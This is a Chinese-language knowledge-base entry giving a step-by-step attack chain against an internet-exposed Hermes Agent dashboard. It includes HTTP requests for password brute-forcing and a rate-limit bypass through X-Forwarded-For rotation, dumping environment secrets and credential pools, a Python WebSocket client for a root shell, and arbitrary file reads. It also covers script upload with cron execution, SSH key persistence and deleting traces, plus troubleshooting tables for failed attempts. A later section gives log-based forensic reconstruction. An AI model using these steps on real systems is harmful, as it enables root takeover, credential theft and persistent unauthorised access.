# Hermes Agent dashboard 公网暴露：口令爆破 → root 控制面 → SSH 公钥持久化 → 植入

> 与既有条目的关系：`hermes-agent-dashboard-default-admin-admin-root-panel-takeov`(491) 讲默认口令 + `/api/fs/write-text` + cron 的 root 命令链；`hermes-agent-password-login-xff-rate-limit-bypass`(524) 讲登录限速绕过；`linux-host-implant-forensics-fake-systemd-grpc-c2`(621) 讲植入体取证。
> 本条补的是**另一组控制面**（`/api/pty` 交互终端、`/api/files/upload-stream`、`/api/files/read`、`/api/env`）以及**从 nginx/secure 日志重建整条入侵链**的方法。三条配合使用。

## 0. 指纹与前置条件

- dashboard 监听 `0.0.0.0:<port>`，或用 nginx 反代把面板挂到 **80/443 公网**（本例即 `/auth/password-login` 直接暴露在 80）。
- 未限制来源 IP；登录失败无账号锁定，只有轻微 429 限速。
- 未认证即可指纹：

```bash
curl -s http://<TARGET>/api/status
# {"version":"...","auth_required":true,"auth_providers":["basic"],...}
curl -s http://<TARGET>/openapi.json | python3 -c 'import sys,json;print("\n".join(json.load(sys.stdin)["paths"]))'
```

`/openapi.json` 是后续所有字段名的**唯一权威来源**——不同版本 `/api/files/upload-stream` 的参数名不一样，发请求前先看 schema，不要照抄别处的 multipart 字段。

## 1. 口令在线爆破（面板直接暴露在公网时）

```http
POST /auth/password-login HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"provider":"basic","username":"admin","password":"<候选口令>"}
```

判据（实测三态）：

| 状态 | 典型响应 | 含义 |
|---|---|---|
| 401 | 32B | 口令错误，继续 |
| 429 | 56B | 触发限速；换 `X-Forwarded-For` 即重置（见 524），或放慢节奏 |
| 200 | 22B + `Set-Cookie: hermes_session_at=…` | 登录成功 |

本例攻击方在 2 分钟内打了 48×401 + 1×429 后拿到 200，说明限速几乎不构成障碍。有 `/root/.hermes/config.yaml` 读权限时优先离线破 scrypt（见 491，零请求零日志）。

常见失败原因：`provider` 必须是 `basic`；字段是 `username` 不是 `user`；必须 `Content-Type: application/json`。

## 2. 登录后先拿环境与凭据（信息面最大的一步）

```http
GET /api/env HTTP/1.1
Host: <TARGET>
Cookie: hermes_session_at=<ticket>
```
实测 200 / 90092B：进程环境变量（云 AK/SK、数据库口令、第三方 token 常在这里）。

```http
GET /api/credentials/pool HTTP/1.1
Host: <TARGET>
Cookie: hermes_session_at=<ticket>
```
实测 200 / 520B：面板自管的凭据池。

## 3. root 交互终端（比 cron 快，一步到位）

面板进程以 root 运行，拿到会话后先换一张 WebSocket 票：

```http
POST /api/auth/ws-ticket HTTP/1.1
Host: <TARGET>
Cookie: hermes_session_at=<ticket>
Content-Length: 2

{}
```
→ 200 / 73B，返回一次性 ticket。

```http
GET /api/pty?ticket=<ticket> HTTP/1.1
Host: <TARGET>
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: <随机>
Sec-WebSocket-Version: 13
```
→ `101 Switching Protocols`，之后就是 root shell 的 PTY（实测 101/0B）。

客户端模板（字段/帧格式以 openapi 为准，票是一次性的、有有效期）：

```python
import asyncio, json, websockets

async def main(ticket):
    async with websockets.connect(f"ws://<TARGET>/api/pty?ticket={ticket}") as ws:
        await ws.send(json.dumps({"type": "input", "data": "id; hostname; whoami\n"}))
        print(await ws.recv())

asyncio.run(main("<ticket>"))
```

判据：回显 `uid=0(root)`。失败常见原因：ticket 过期/复用；代理层不支持 Upgrade（nginx 需 `proxy_http_version 1.1` + `Upgrade`/`Connection` 透传）；帧类型猜错（先用浏览器 DevTools 录一次真实帧）。

## 4. 任意文件读

```http
GET /api/files/read?path=/etc/ssh/sshd_config HTTP/1.1
Host: <TARGET>
Cookie: hermes_session_at=<ticket>
```
实测 200 / 5148B。同类可读：`/etc/passwd`、`/root/.hermes/config.yaml`、`/root/.ssh/authorized_keys`、`/tmp/*` 命令输出文件。目录穿越/绝对路径未做白名单（实测直接读绝对路径）。

## 5. 任意命令执行（脚本上传 + cron no_agent）

与 491 的 `/api/fs/write-text` 是**两条独立路径**；本条走上传 + cron：

```http
POST /api/files/upload-stream HTTP/1.1
Host: <TARGET>
Cookie: hermes_session_at=<ticket>
Content-Type: multipart/form-data; boundary=...
```
body 为脚本/二进制；实测 200 / 269B。字段名以 `/openapi.json` 的 `requestBody` 为准（常见为 `file` + 目标路径/文件名）。

```http
POST /api/cron/jobs HTTP/1.1
Host: <TARGET>
Cookie: hermes_session_at=<ticket>
Content-Type: application/json

{"name":"hc-cache-refresh","script":"<上传后的脚本名>","no_agent":true,"schedule":{...}}
```
实测 200 / 786B，返回 job id。
- `no_agent:true` 才是纯 shell 执行；`schedule` 结构以 openapi 为准（同产品也见过 `"* * * * *"` 字符串写法，见 491）。
- `script` 只填脚本目录下的文件名，不写绝对路径。

```http
POST /api/cron/jobs/<id>/trigger HTTP/1.1
```
实测 200 / 841B，`next_run_at` 顺延到下一整分钟，等 ticker（≤60s）执行，再用 `/api/files/read` 读输出（攻击方把输出写到 `/tmp/.hdx*` 这类隐藏文件）。

判据：读回 `uid=0(root)` 或自定义标记。失败常见原因：`no_agent` 拼错/未加；script 名与实际文件不符；ticker 未运行（看其它每分钟 job 的 `last_status`）；输出路径权限。

## 6. 持久化：写 root 的 authorized_keys

1. 先读 `/etc/ssh/sshd_config` 确认 `PubkeyAuthentication yes`、`PermitRootLogin` 允许。
2. 生成专用密钥，通过文件写/上传接口写 `/root/.ssh/authorized_keys`（已有内容先备份成 `~/.ssh/.ak.orig.YYYYMMDD`，这是常见操作手势，取证时可直接找）。
3. `ssh -i <key> root@<TARGET>` 验证。

本例攻击方 19:19–23:21 用该 key 以 root 登录 **109 次**，把面板权限升级成了长期稳定的 SSH 入口。要点：面板会话 12h 过期，SSH key 不会——持久化这一步比 RCE 本身更值钱。

## 7. 清理痕迹（攻击方视角，防守方要知道看哪里）

```http
DELETE /api/cron/jobs/<id> HTTP/1.1
```
实测 200 / 11B。但 **nginx access.log 不会删**，`/root/.hermes/cron/output/<jobid>/<时间>.md` 也会留一条任务记录（本例：`Job hc-cache-refresh / Mode no_agent (script) / silent`）。

## 8. 从日志重建整条入侵链（只读，防守/取证）

在已控主机上按顺序看三处，时间线一对就闭合：

```bash
# ① Web 入口：面板 API 的异常序列
grep -aE '/auth/password-login|/api/(pty|env|credentials|files|cron)' /var/log/nginx/access.log
```

典型序列（本例 +08:00）：

```
18:55:16  POST /auth/password-login 401 32     ×48（其间 1×429 56B）
18:57:27  POST /auth/password-login 200 22     ← 破口
18:57:39  GET  /api/env 200 90092
18:57:42  GET  /api/credentials/pool 200 520
18:58:39  GET  /api/pty?ticket=… 101 0        ← root 终端
19:01:24  POST /api/cron/jobs 200 786
19:02:35  GET  /api/files/read?path=/tmp/.vpc_sweep.log 200 2266
19:02:36  GET  /api/files/read?path=/tmp/.scan2.sh 200 583
19:16:51  GET  /api/files/read?path=/etc/ssh/sshd_config 200 5148
19:19:42  GET  /api/files/read?path=/tmp/.hkey 200 535   ← 取走私钥
19:25:13  DELETE /api/cron/jobs/f2dfddacc64b 200 11      ← 清 cron
```

```bash
# ② 登录链：同一 IP 的 publickey 登录次数与指纹
grep -aE 'Accepted (publickey|password)' /var/log/secure /var/log/auth.log* | tail -200
ssh-keygen -lf /root/.ssh/authorized_keys
ls -la /root/.ssh/; ls -la /root/.ssh/.ak.orig.* 2>/dev/null
```

```bash
# ③ 面板自己的执行记录
find /root/.hermes/cron/output -type f -newermt '<日期>' -exec echo '--- {}' \; -exec cat {} \;
```

**判据（交叉三条才算定性）**
1. 同一外部 IP 在 access.log 里先出现 401 爆破、再出现 200 + `/api/pty` 101 或 `/api/files/read?path=/etc/ssh/sshd_config`；
2. 同一 IP 在 secure 里出现 `Accepted publickey for root`，且 key 指纹能在 `authorized_keys` 里对上；
3. 该 key 的登录开始时间晚于面板 200、早于后续植入体落盘（`stat -c %z` 看 birth，见 621）。

**归属边界（必须写清）**：若该外部 IP 是授权运维/平台资产并能提供工单，或 200 系伪造日志，则入侵判定不成立。日志重建只能证明"这条链发生过"，不能单独证明"是谁"。

## 9. 失败/误判清单

| 现象 | 原因 |
|---|---|
| 登录一直 401 | provider/字段名/Content-Type 不对；口令已改（回 config.yaml 离线破） |
| 一直 429 | 同 IP 计数；换 `X-Forwarded-For`（524）或放慢 |
| ws-ticket 200 但 pty 连不上 | ticket 过期/单次；反代未透传 Upgrade；帧格式猜错 |
| `/api/files/read` 404/空 | 路径不存在或无权限（面板为 root 时基本都能读）；注意 URL 编码 |
| cron 建了不执行 | `no_agent` 非 true；script 未落在脚本目录；ticker 未跑；先看 jobs 的 `last_state` |
| 只看到 101 没看到文件读 | 攻击方用 PTY 直接操作，文件动作不在 access.log 里——要结合 shell history/auditd |
| 认定"主机干净" | 反向连接型植入不监听端口，`ss -lntp` 干净不等于无害（621） |
